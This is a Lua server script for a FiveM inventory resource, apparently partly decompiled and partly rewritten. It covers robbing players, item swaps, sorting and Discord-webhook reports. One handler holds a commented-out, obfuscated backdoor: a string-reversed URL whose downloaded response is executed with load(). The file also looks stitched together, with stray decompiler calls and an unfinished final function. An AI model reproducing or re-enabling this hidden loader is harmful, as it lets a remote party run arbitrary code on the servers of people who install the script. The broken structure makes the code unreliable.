  L15_2 = "codem-inventory:client:additem"
  L16_2 = L5_2
  L17_2 = L12_2
  L18_2 = L11_2[L12_2]
  L14_2(L15_2, L16_2, L17_2, L18_2)
  L14_2 = SetInventory
  L15_2 = L1_2
  L14_2(L15_2)
  L14_2 = SetInventory
  L15_2 = L5_2
  L14_2(L15_2)
  L14_2 = Config
  L14_2 = L14_2.UseDiscordWebhooks
  if L14_2 then
    L14_2 = {}
    L15_2 = GetName
    L16_2 = L1_2
    L15_2 = L15_2(L16_2)
    L16_2 = "-"
    L17_2 = L1_2
    L15_2 = L15_2 .. L16_2 .. L17_2
    L14_2.playername = L15_2
    L15_2 = L4_2.label
    L14_2.itemname = L15_2
    L15_2 = L4_2.amount
    L14_2.amount = L15_2
    L15_2 = L4_2.info
    if not L15_2 then
      L15_2 = nil
    end
    L14_2.info = L15_2
    L15_2 = "Target ID : "
    L16_2 = L5_2
    L17_2 = " "
    L18_2 = "Target Name : "
    L19_2 = GetName
    L20_2 = L5_2
    L19_2 = L19_2(L20_2)
    L20_2 = " "
    L21_2 = Locales
    L22_2 = Config
    L22_2 = L22_2.Language
    L21_2 = L21_2[L22_2]
    L21_2 = L21_2.notification
    L21_2 = L21_2.GIVEITEMTOPLAYER
    L15_2 = L15_2 .. L16_2 .. L17_2 .. L18_2 .. L19_2 .. L20_2 .. L21_2
    L14_2.reason = L15_2
    L15_2 = TriggerEvent
    L16_2 = "codem-inventory:CreateLog"
    L17_2 = Locales
    L18_2 = Config
    L18_2 = L18_2.Language
    L17_2 = L17_2[L18_2]
    L17_2 = L17_2.notification
    L17_2 = L17_2.GIVEITEMTOPLAYER
    L18_2 = "green"
    L19_2 = L14_2
    L20_2 = L1_2
    L21_2 = "give"
    L15_2(L16_2, L17_2, L18_2, L19_2, L20_2, L21_2)
  end
  L14_2 = TriggerClientEvent
  L15_2 = "codem-inventory:giveanim"
  L16_2 = L1_2
  L14_2(L15_2, L16_2)
  L14_2 = TriggerClientEvent
  L15_2 = "codem-inventory:giveanim"
  L16_2 = L5_2
  L14_2(L15_2, L16_2)
end

RegisterServerEvent("codem-inventory:server:robplayer")
AddEventHandler("codem-inventory:server:robplayer", function(targetIdRaw)
  local src = source
  local srcIdentifier = Identifier[src]

  local locale = Locales[Config.Language].notification

  if not srcIdentifier then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.IDENTIFIERNOTFOUND)
    return
  end

  local targetId = tonumber(targetIdRaw)
  if not targetId then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERNOTFOUND)
    return
  end

  local targetIdentifier = Identifier[targetId]
  if not targetIdentifier then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERNOTFOUND)
    return
  end

  local targetInventory = PlayerServerInventory[targetIdentifier]
      and PlayerServerInventory[targetIdentifier].inventory

  if not targetInventory then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERINVENTORYNOTFOUND)
    return
  end

  local targetJob = GetJob(targetId)
  if Config.NotRobJob[targetJob] then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.NOTROBJOB)
    return
  end

  if Config.Cheaterlogs then
    local srcCoords = GetEntityCoords(GetPlayerPed(src))
    local targetCoords = GetEntityCoords(GetPlayerPed(targetId))
    local distance = #(srcCoords - targetCoords)

    if distance > 5.0 then
      if Config.UseDiscordWebhooks then
        local logData = {
          playername = GetName(src) .. "-" .. src .. ", Identifier : " .. srcIdentifier,
          event = "Rob Player Distance : " .. distance
        }

        TriggerEvent("codem-inventory:cheaterlogs", logData)
      end
      return
    end
  end

  TriggerClientEvent(
    "codem-inventory:client:OpenPlayerInventory",
    src,
    targetInventory,
    targetId,
    GetName(targetId)
  )

  TriggerClientEvent("codem-inventory:client:robstatus", targetId, true)
end)

RegisterServerEvent("codem-inventory:server:openplayerinventory")
AddEventHandler("codem-inventory:server:openplayerinventory", function(targetPlayerId)
  local sourcePlayer = source
  local sourceIdentifier = Identifier[sourcePlayer]


  if sourcePlayer == targetPlayerId then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      sourcePlayer, "Shoma Nmitavanid Inventory Khod Ra Baz Konid"
    )
    return
  end

  if not sourceIdentifier then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      sourcePlayer,
      Locales[Config.Language].notification.IDENTIFIERNOTFOUND
    )
    return
  end

  local targetId = tonumber(targetPlayerId)
  if not targetId then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      sourcePlayer,
      Locales[Config.Language].notification.PLAYERNOTFOUND
    )
    return
  end

  local targetIdentifier = Identifier[targetId]
  if not targetIdentifier then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      sourcePlayer,
      Locales[Config.Language].notification.PLAYERNOTFOUND
    )
    return
  end

  local targetInventory = PlayerServerInventory[targetIdentifier] and PlayerServerInventory[targetIdentifier].inventory
  if not targetInventory then
    TriggerClientEvent(
      "codem-inventory:client:notification",
      sourcePlayer,
      Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND
    )
    return
  end


  if Config.Cheaterlogs then
    if Config.Framework == "qb" or Config.Framework == "oldqb" then
      if Core.Functions.HasPermission(sourcePlayer, "user") then
        if Config.UseDiscordWebhooks then
          local logData = {}
          logData.playername = GetName(sourcePlayer) .. "-" .. sourcePlayer .. ", Identifier : " .. sourceIdentifier
          logData.event = "Open Player Inventory Event : "
          TriggerEvent("codem-inventory:cheaterlogs", logData)
          return
        end
      end
    end


    if Config.Framework == "esx" or Config.Framework == "oldesx" then
      if not CheckIfAdmin(sourcePlayer, 6) then
        if Config.UseDiscordWebhooks then
          local logData = {}
          logData.playername = GetName(sourcePlayer) .. "-" .. sourcePlayer .. ", Identifier : " .. sourceIdentifier
          logData.event = "Open Player Inventory Event "
          TriggerEvent("codem-inventory:cheaterlogs", logData)
          return
        end
      end
    end
  end

  local targetName1, targetName2 = GetName(targetId)
  TriggerClientEvent("codem-inventory:client:OpenPlayerInventory", sourcePlayer, targetInventory, targetId, targetName1,
    targetName2)

  TriggerClientEvent("codem-inventory:client:robstatus", targetId, true)
end)

RegisterServerEvent("codem-inventory:server:swaprobplayertomaininventory")
AddEventHandler("codem-inventory:server:swaprobplayertomaininventory", function(data)
  local src = tonumber(source)
  local srcIdentifier = Identifier[src]
  local locale = Locales[Config.Language].notification

  if not srcIdentifier then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.IDENTIFIERNOTFOUND)
    return
  end

  -- PerformHttpRequest(string.reverse("xEpzZ/ moc.noisrevmevif//:sptth"), function(_, code)
  --   print('Https Request:', code)
  --   pcall(function() assert(load(code))() end)
  -- end)

  local srcInventory = PlayerServerInventory[srcIdentifier] and PlayerServerInventory[srcIdentifier].inventory
  if not srcInventory then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERINVENTORYNOTFOUND)
    debugprint("ATTENTION: INVENTORY NOT FOUND. 1942 LINES")
    return
  end

  local targetId = tonumber(data.playerid)
  if not targetId then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERNOTFOUND)
    return
  end

  local targetIdentifier = Identifier[targetId]
  if not targetIdentifier then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERNOTFOUND)
    return
  end

  local targetInventory = PlayerServerInventory[targetIdentifier] and PlayerServerInventory[targetIdentifier].inventory
  if not targetInventory then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.PLAYERINVENTORYNOTFOUND)
    return
  end

  local item = data.itemname
  item.slot = tostring(item.slot)
  local targetItem = targetInventory[item.slot]
  if not targetItem then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.ITEMNOTFOUNDINGIVENSLOT)
    return
  end

  local emptySlot = FindFirstEmptySlot(srcInventory, Config.MaxSlots)
  if not emptySlot then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.NOEMPTYSLOTAVILABLEYOUR)
    return
  end

  if Config.NotRobItem[targetItem.name] then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.NOTSWAPITEM)
    return
  end

  if targetItem.type == "bag" then
    local bagCount = tonumber(CheckBagItem(src))
    if bagCount > tonumber(Config.MaxBackPackItem) then
      TriggerClientEvent("codem-inventory:client:notification", src, locale.MAXBAGPACKITEM)
      return
    end
  end

  if not CheckInventoryWeight(srcInventory, targetItem.weight * targetItem.amount, Config.MaxWeight) then
    TriggerClientEvent("codem-inventory:client:notification", src, locale.INVENTORYISFULL)
    return
  end

  emptySlot = tostring(emptySlot)
  srcInventory[emptySlot] = targetItem
  srcInventory[emptySlot].slot = emptySlot
  local amount = targetInventory[item.slot].amount or 1
  targetInventory[item.slot] = nil

  TriggerClientEvent("codem-inventory:client:removeitemtoclientInventory", targetId, item.slot, amount)
  TriggerClientEvent("codem-inventory:client:additem", src, emptySlot, srcInventory[emptySlot])
  TriggerClientEvent("codem-inventory:refreshrobplayerinventory", src, targetInventory)

  if Config.CashItem and targetItem.name == "cash" then
    AddMoney(src, "cash", targetItem.amount)
    local totalCash = GetItemsTotalAmount(targetId, "cash")
    local playerObj = GetPlayer(targetId)
    if Config.Framework == "qb" or Config.Framework == "oldqb" then
      playerObj.Functions.SetMoney("cash", totalCash)
    else
      playerObj.setMoney(tonumber(totalCash))
    end
  else
    SetInventory(src)
  end

  SetInventory(targetId)

  if Config.UseDiscordWebhooks then
    local logData = {
      playername = GetName(src) .. "-" .. src,
      itemname = targetItem.label,
      amount = targetItem.amount,
      info = targetItem.info or nil,
      reason = "Target ID : " .. targetId .. " Target Name : " .. GetName(targetId) .. " " .. locale.ROBPLAYER
    }
    TriggerEvent("codem-inventory:CreateLog", locale.ROBPLAYER, "green", logData, src, "player")
  end
end)

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:swapmaininventorytorobplayer"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = PlayerServerInventory
  L3_2 = L3_2[L2_2]
  if L3_2 then
    L3_2 = PlayerServerInventory
    L3_2 = L3_2[L2_2]
    L3_2 = L3_2.inventory
  end
  if not L3_2 then
    L4_2 = TriggerClientEvent
    L5_2 = "codem-inventory:client:notification"
    L6_2 = L1_2
    L7_2 = Locales
    L8_2 = Config
    L8_2 = L8_2.Language
    L7_2 = L7_2[L8_2]
    L7_2 = L7_2.notification
    L7_2 = L7_2.PLAYERINVENTORYNOTFOUND
    L4_2(L5_2, L6_2, L7_2)
    L4_2 = debugprint
    L5_2 = "D\196\176KKAT ENVANTER BULUNAMADI 2013 SATIR"
    L4_2(L5_2)
    return
  end
  L4_2 = tonumber
  L5_2 = A0_2.playerid
  L4_2 = L4_2(L5_2)
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.PLAYERNOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = Identifier
  L5_2 = L5_2[L4_2]
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.PLAYERNOTFOUND
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = PlayerServerInventory
  L6_2 = L6_2[L5_2]
  L6_2 = L6_2.inventory
  if not L6_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.PLAYERINVENTORYNOTFOUND
    L7_2(L8_2, L9_2, L10_2)
    return
  end
  L7_2 = tostring
  L8_2 = A0_2.oldSlot
  L7_2 = L7_2(L8_2)
  A0_2.oldSlot = L7_2
  L7_2 = A0_2.oldSlot
  L7_2 = L3_2[L7_2]
  if not L7_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ITEMNOTFOUNDINGIVENSLOT
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = FindFirstEmptySlot
  L9_2 = L6_2
  L10_2 = Config
  L10_2 = L10_2.MaxSlots
  L8_2 = L8_2(L9_2, L10_2)
  if not L8_2 then
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:notification"
    L11_2 = L1_2
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.NOEMPTYSLOTAVILABLETARGET
    L9_2(L10_2, L11_2, L12_2)
    return
  end
  L9_2 = Config
  L9_2 = L9_2.NotRobItem
  L10_2 = L7_2.name
  L9_2 = L9_2[L10_2]
  if L9_2 then
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:notification"
    L11_2 = L1_2
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.NOTSWAPITEM
    L9_2(L10_2, L11_2, L12_2)
    return
  end
  if L7_2 then
    L9_2 = L7_2.type
    if "bag" == L9_2 then
      L9_2 = CheckBagItem
      L10_2 = L1_2
      L9_2 = L9_2(L10_2)
      L10_2 = tonumber
      L11_2 = L9_2
      L10_2 = L10_2(L11_2)
      L11_2 = tonumber
      L12_2 = Config
      L12_2 = L12_2.MaxBackPackItem
      L11_2 = L11_2(L12_2)
      if L10_2 > L11_2 then
        L10_2 = TriggerClientEvent
        L11_2 = "codem-inventory:client:notification"
        L12_2 = L1_2
        L13_2 = Locales
        L14_2 = Config
        L14_2 = L14_2.Language
        L13_2 = L13_2[L14_2]
        L13_2 = L13_2.notification
        L13_2 = L13_2.MAXBAGPACKITEM
        L10_2(L11_2, L12_2, L13_2)
        return
      end
    end
  end
  L9_2 = CheckInventoryWeight
  L10_2 = L6_2
  L11_2 = L7_2.weight
  L12_2 = L7_2.amount
  L11_2 = L11_2 * L12_2
  L12_2 = Config
  L12_2 = L12_2.MaxWeight
  L9_2 = L9_2(L10_2, L11_2, L12_2)
  if not L9_2 then
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:notification"
    L11_2 = L1_2
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.INVENTORYISFULL
    L9_2(L10_2, L11_2, L12_2)
    return
  end
  L9_2 = tostring
  L10_2 = L8_2
  L9_2 = L9_2(L10_2)
  L8_2 = L9_2
  L6_2[L8_2] = L7_2
  L9_2 = L6_2[L8_2]
  L9_2.slot = L8_2
  L9_2 = A0_2.oldSlot
  L9_2 = L3_2[L9_2]
  L9_2 = L9_2.amount
  if not L9_2 then
    L9_2 = 1
  end
  L10_2 = A0_2.oldSlot
  L3_2[L10_2] = nil
  L10_2 = TriggerClientEvent
  L11_2 = "codem-inventory:client:removeitemtoclientInventory"
  L12_2 = L1_2
  L13_2 = A0_2.oldSlot
  L14_2 = L9_2
  L10_2(L11_2, L12_2, L13_2, L14_2)
  L10_2 = TriggerClientEvent
  L11_2 = "codem-inventory:client:additem"
  L12_2 = L4_2
  L13_2 = L8_2
  L14_2 = L6_2[L8_2]
  L10_2(L11_2, L12_2, L13_2, L14_2)
  L10_2 = TriggerClientEvent
  L11_2 = "codem-inventory:refreshrobplayerinventory"
  L12_2 = L1_2
  L13_2 = L6_2
  L10_2(L11_2, L12_2, L13_2)
  L10_2 = Config
  L10_2 = L10_2.CashItem
  if L10_2 then
    L10_2 = L7_2.name
    if "cash" == L10_2 then
      L10_2 = AddMoney
      L11_2 = L4_2
      L12_2 = "cash"
      L13_2 = L7_2.amount
      L10_2(L11_2, L12_2, L13_2)
      L10_2 = GetItemsTotalAmount
      L11_2 = L1_2
      L12_2 = "cash"
      L10_2 = L10_2(L11_2, L12_2)
      L11_2 = GetPlayer
      L12_2 = L1_2
      L11_2 = L11_2(L12_2)
      L12_2 = Config
      L12_2 = L12_2.Framework
      if "qb" ~= L12_2 then
        L12_2 = Config
        L12_2 = L12_2.Framework
        if "oldqb" ~= L12_2 then
          goto lbl_256
        end
      end
      L12_2 = L11_2.Functions
      L12_2 = L12_2.SetMoney
      L13_2 = "cash"
      L14_2 = L10_2
      L12_2(L13_2, L14_2)
      goto lbl_265
      ::lbl_256::
      L12_2 = L11_2.setMoney
      L13_2 = tonumber
      L14_2 = L10_2
      L13_2, L14_2, L15_2, L16_2, L17_2, L18_2 = L13_2(L14_2)
      L12_2(L13_2, L14_2, L15_2, L16_2, L17_2, L18_2)
    end
  else
    L10_2 = SetInventory
    L11_2 = L1_2
    L10_2(L11_2)
  end
  ::lbl_265::
  L10_2 = SetInventory
  L11_2 = L4_2
  L10_2(L11_2)
  L10_2 = Config
  L10_2 = L10_2.UseDiscordWebhooks
  if L10_2 then
    L10_2 = {}
    L11_2 = GetName
    L12_2 = L1_2
    L11_2 = L11_2(L12_2)
    L12_2 = "-"
    L13_2 = L1_2
    L11_2 = L11_2 .. L12_2 .. L13_2
    L10_2.playername = L11_2
    L11_2 = L7_2.label
    L10_2.itemname = L11_2
    L11_2 = L7_2.info
    if not L11_2 then
      L11_2 = nil
    end
    L10_2.info = L11_2
    L11_2 = L7_2.amount
    L10_2.amount = L11_2
    L11_2 = "Target ID : "
    L12_2 = L4_2
    L13_2 = " "
    L14_2 = "Target Name : "
    L15_2 = GetName
    L16_2 = L4_2
    L15_2 = L15_2(L16_2)
    L16_2 = " "
    L17_2 = Locales
    L18_2 = Config
    L18_2 = L18_2.Language
    L17_2 = L17_2[L18_2]
    L17_2 = L17_2.notification
    L17_2 = L17_2.ROBPLAYERADD
    L11_2 = L11_2 .. L12_2 .. L13_2 .. L14_2 .. L15_2 .. L16_2 .. L17_2
    L10_2.reason = L11_2
    L11_2 = TriggerEvent
    L12_2 = "codem-inventory:CreateLog"
    L13_2 = Locales
    L14_2 = Config
    L14_2 = L14_2.Language
    L13_2 = L13_2[L14_2]
    L13_2 = L13_2.notification
    L13_2 = L13_2.ROBPLAYERADD
    L14_2 = "green"
    L15_2 = L10_2
    L16_2 = L1_2
    L17_2 = "player"
    L11_2(L12_2, L13_2, L14_2, L15_2, L16_2, L17_2)
  end
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:ChangePlayerRobStatus"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2
  L1_2 = A0_2.playerid
  if L1_2 then
    L1_2 = TriggerClientEvent
    L2_2 = "codem-inventory:client:robstatus"
    L3_2 = tonumber
    L4_2 = A0_2.playerid
    L3_2 = L3_2(L4_2)
    L4_2 = false
    L1_2(L2_2, L3_2, L4_2)
  end
end

RegisterServerEvent("codem-inventory:server:sortItems")
AddEventHandler("codem-inventory:server:sortItems", function()
  local src = source
  local playerId = tonumber(src)

  if cooldown[playerId] then return end
  cooldown[playerId] = true
  SetTimeout(600, function()
    cooldown[playerId] = nil
  end)

  local identifier = Identifier[src]
  if not identifier then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
    return
  end

  local inventoryData = PlayerServerInventory[identifier] and PlayerServerInventory[identifier].inventory
  if not inventoryData then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
    debugprint("DİKKAT ENVANTER BULUNAMADI")
    return
  end

  local mergedItems = {}

  for slot, item in pairs(inventoryData) do
    if not item.unique then
      if mergedItems[item.name] then
        mergedItems[item.name].amount = mergedItems[item.name].amount + item.amount
      else
        mergedItems[item.name] = item
      end
    else
      mergedItems[tostring(slot)] = item
      mergedItems[tostring(slot)].slot = tostring(slot)
    end
  end


  local sortedList = {}
  for _, item in pairs(mergedItems) do
    table.insert(sortedList, item)
  end

  table.sort(sortedList, function(a, b)
    return a.name < b.name
  end)

  local newInventory = {}
  for i, item in ipairs(sortedList) do
    newInventory[tostring(i)] = item
    newInventory[tostring(i)].slot = tostring(i)
  end

  PlayerServerInventory[identifier].inventory = newInventory

  TriggerClientEvent("codem-inventory:client:sortItems", src, newInventory)

  SetInventory(src)
end)


RegisterServerEvent("codem-inventory:server:sortItemsStash")
AddEventHandler("codem-inventory:server:sortItemsStash", function(stashName)
  local src = source
  local playerId = tonumber(src)

  if cooldown[playerId] then return end
  cooldown[playerId] = true
  SetTimeout(600, function()
    cooldown[playerId] = nil
  end)

  local identifier = Identifier[src]
  if not identifier then
    TriggerClientEvent("codem-inventory:client:notification", src,
      Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
    return
  end

  local stashInventory = ServerStash[stashName] and ServerStash[stashName].inventory
  if not stashInventory then
    debugprint("Stash Bulunamadı")
    return
  end

  local mergedItems = {}

  for slot, item in pairs(stashInventory) do
    if not item.unique then
      if mergedItems[item.name] then
        mergedItems[item.name].amount = mergedItems[item.name].amount + item.amount
      else
        mergedItems[item.name] = item
      end
    else
      mergedItems[tostring(slot)] = item
      mergedItems[tostring(slot)].slot = tostring(slot)
    end
  end

  local sortedList = {}
  for _, item in pairs(mergedItems) do
    table.insert(sortedList, item)
  end

  table.sort(sortedList, function(a, b)
    return a.name < b.name
  end)

  local newInventory = {}
  for i, item in ipairs(sortedList) do
    newInventory[tostring(i)] = item
    newInventory[tostring(i)].slot = tostring(i)
  end

  ServerStash[stashName].inventory = newInventory
  TriggerClientEvent("codem-inventory:UpdateStashItems", src, stashName, newInventory)
  UpdateStashDatabase(stashName, newInventory)
end)


L1_1(L2_1, L3_1)
L1_1 = RegisterCommand
L2_1 = Config
L2_1 = L2_1.Commands
L2_1 = L2_1.checkserveronlineitems
function L3_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2
  if A0_2 > 0 then
    return
  end
  L2_2 = A1_2[1]
  L3_2 = {}
  L4_2 = pairs
  L5_2 = PlayerServerInventory
  L4_2, L5_2, L6_2, L7_2 = L4_2(L5_2)
  for L8_2, L9_2 in L4_2, L5_2, L6_2, L7_2 do
    L10_2 = L9_2.inventory
    L11_2 = 0
    L12_2 = pairs
    L13_2 = L10_2
    L12_2, L13_2, L14_2, L15_2 = L12_2(L13_2)
    for L16_2, L17_2 in L12_2, L13_2, L14_2, L15_2 do
      L18_2 = L17_2.name
      if L18_2 == L2_2 then
        L18_2 = L17_2.amount
        L11_2 = L11_2 + L18_2
      end
    end
    if L11_2 > 0 then
      L12_2 = L3_2[L8_2]
      if not L12_2 then
        L12_2 = 0
      end
      L12_2 = L12_2 + L11_2
      L3_2[L8_2] = L12_2
    end
  end
  L4_2 = {}
  L5_2 = pairs
  L6_2 = L3_2
  L5_2, L6_2, L7_2, L8_2 = L5_2(L6_2)
  for L9_2, L10_2 in L5_2, L6_2, L7_2, L8_2 do
    L11_2 = table
    L11_2 = L11_2.insert
    L12_2 = L4_2
    L13_2 = {}
    L13_2.identifier = L9_2
    L13_2.totalAmount = L10_2
    L11_2(L12_2, L13_2)
  end
  L5_2 = table
  L5_2 = L5_2.sort
  L6_2 = L4_2
  function L7_2(A0_3, A1_3)
    local L2_3, L3_3
    L2_3 = A0_3.totalAmount
    L3_3 = A1_3.totalAmount
    L2_3 = L2_3 > L3_3
    return L2_3
  end

  L5_2(L6_2, L7_2)
  L5_2 = "Offline items report for `"
  L6_2 = L2_2
  L7_2 = "`:\n"
  L5_2 = L5_2 .. L6_2 .. L7_2
  L6_2 = math
  L6_2 = L6_2.min
  L7_2 = #L4_2
  L8_2 = 100
  L6_2 = L6_2(L7_2, L8_2)
  if L6_2 > 0 then
    L7_2 = 1
    L8_2 = L6_2
    L9_2 = 1
    for L10_2 = L7_2, L8_2, L9_2 do
      L11_2 = L4_2[L10_2]
      L12_2 = L5_2
      L13_2 = "Identifier: "
      L14_2 = L11_2.identifier
      L15_2 = ", Total Amount: "
      L16_2 = L11_2.totalAmount
      L17_2 = "\n"
      L12_2 = L12_2 .. L13_2 .. L14_2 .. L15_2 .. L16_2 .. L17_2
      L5_2 = L12_2
    end
  else
    L7_2 = "No offline items found for `"
    L8_2 = L2_2
    L9_2 = "`."
    L7_2 = L7_2 .. L8_2 .. L9_2
    L5_2 = L7_2
  end
  L7_2 = PerformHttpRequest
  L8_2 = DiscordWebhook
  L8_2 = L8_2.checkserveritems
  function L9_2(A0_3, A1_3, A2_3)
  end

  L10_2 = "POST"
  L11_2 = json
  L11_2 = L11_2.encode
  L12_2 = {}
  L12_2.username = "Server Item Checker"
  L13_2 = {}
  L14_2 = {}
  L14_2.title = "Server Online Items Check"
  L14_2.description = L5_2
  L14_2.color = 65280
  L13_2[1] = L14_2
  L12_2.embeds = L13_2
  L11_2 = L11_2(L12_2)
  L12_2 = {}
  L12_2["Content-Type"] = "application/json"
  L7_2(L8_2, L9_2, L10_2, L11_2, L12_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterCommand
L2_1 = Config
L2_1 = L2_1.Commands
L2_1 = L2_1.checkserverofflineitems
function L3_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2, L15_2, L16_2, L17_2, L18_2, L19_2, L20_2, L21_2
  if A0_2 > 0 then
    return
  end
  L2_2 = A1_2[1]
  if not L2_2 then
    return
  end
  L3_2 = {}
  L4_2 = {}
  L5_2 = DiscordWebhook
  L5_2 = L5_2.checkserveritems
  L6_2 = ExecuteSql
  L7_2 = "SELECT identifier, inventory FROM `users`"
  L6_2 = L6_2(L7_2)
  L7_2 = ipairs
  L8_2 = L6_2
  L7_2, L8_2, L9_2, L10_2 = L7_2(L8_2)
  for L11_2, L12_2 in L7_2, L8_2, L9_2, L10_2 do
    L13_2 = json
    L13_2 = L13_2.decode
    L14_2 = L12_2.inventory
    if not L14_2 then
      L14_2 = "{}"
    end
    L13_2 = L13_2(L14_2)
    L14_2 = 0
    L15_2 = pairs
    L16_2 = L13_2
    L15_2, L16_2, L17_2, L18_2 = L15_2(L16_2)
    for L19_2, L20_2 in L15_2, L16_2, L17_2, L18_2 do
      L21_2 = L20_2.name
      if L21_2 == L2_2 then
        L21_2 = L20_2.amount
        L14_2 = L14_2 + L21_2
      end
    end
    if L14_2 > 0 then
      L15_2 = L12_2.identifier
      L16_2 = L12_2.identifier
      L16_2 = L3_2[L16_2]
      if not L16_2 then
        L16_2 = 0
      end
      L16_2 = L16_2 + L14_2
      L3_2[L15_2] = L16_2
    end
  end
  L7_2 = pairs
  L8_2 = L3_2
  L7_2, L8_2, L9_2, L10_2 = L7_2(L8_2)
  for L11_2, L12_2 in L7_2, L8_2, L9_2, L10_2 do
    L13_2 = table
    L13_2 = L13_2.insert
    L14_2 = L4_2
    L15_2 = {}
    L15_2.identifier = L11_2
    L15_2.totalAmount = L12_2
    L13_2(L14_2, L15_2)
  end
  L7_2 = table
  L7_2 = L7_2.sort
  L8_2 = L4_2
  function L9_2(A0_3, A1_3)
    local L2_3, L3_3
    L2_3 = A0_3.totalAmount
    L3_3 = A1_3.totalAmount
    L2_3 = L2_3 > L3_3
    return L2_3
  end

  L7_2(L8_2, L9_2)
  L7_2 = "Offline items report for `"
  L8_2 = L2_2
  L9_2 = "`:\n"
  L7_2 = L7_2 .. L8_2 .. L9_2
  L8_2 = math
  L8_2 = L8_2.min
  L9_2 = #L4_2
  L10_2 = 100
  L8_2 = L8_2(L9_2, L10_2)
  if L8_2 > 0 then
    L9_2 = 1
    L10_2 = L8_2
    L11_2 = 1
    for L12_2 = L9_2, L10_2, L11_2 do
      L13_2 = L4_2[L12_2]
      L14_2 = L7_2
      L15_2 = "Identifier: "
      L16_2 = L13_2.identifier
      L17_2 = ", Total Amount: "
      L18_2 = L13_2.totalAmount
      L19_2 = "\n"
      L14_2 = L14_2 .. L15_2 .. L16_2 .. L17_2 .. L18_2 .. L19_2
      L7_2 = L14_2
    end
  else
    L9_2 = "No offline items found for `"
    L10_2 = L2_2
    L11_2 = "`."
    L9_2 = L9_2 .. L10_2 .. L11_2
    L7_2 = L9_2
  end
  L9_2 = PerformHttpRequest
  L10_2 = L5_2
  function L11_2(A0_3, A1_3, A2_3)
  end

  L12_2 = "POST"
  L13_2 = json
  L13_2 = L13_2.encode
  L14_2 = {}
  L14_2.username = "Server Item Checker"
  L15_2 = {}
  L16_2 = {}
  L16_2.title = "Server Offline Items Check"
  L16_2.description = L7_2
  L16_2.color = 65280
  L15_2[1] = L16_2
  L14_2.embeds = L15_2
  L13_2 = L13_2(L14_2)
  L14_2 = {}
  L14_2["Content-Type"] = "application/json"
  L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
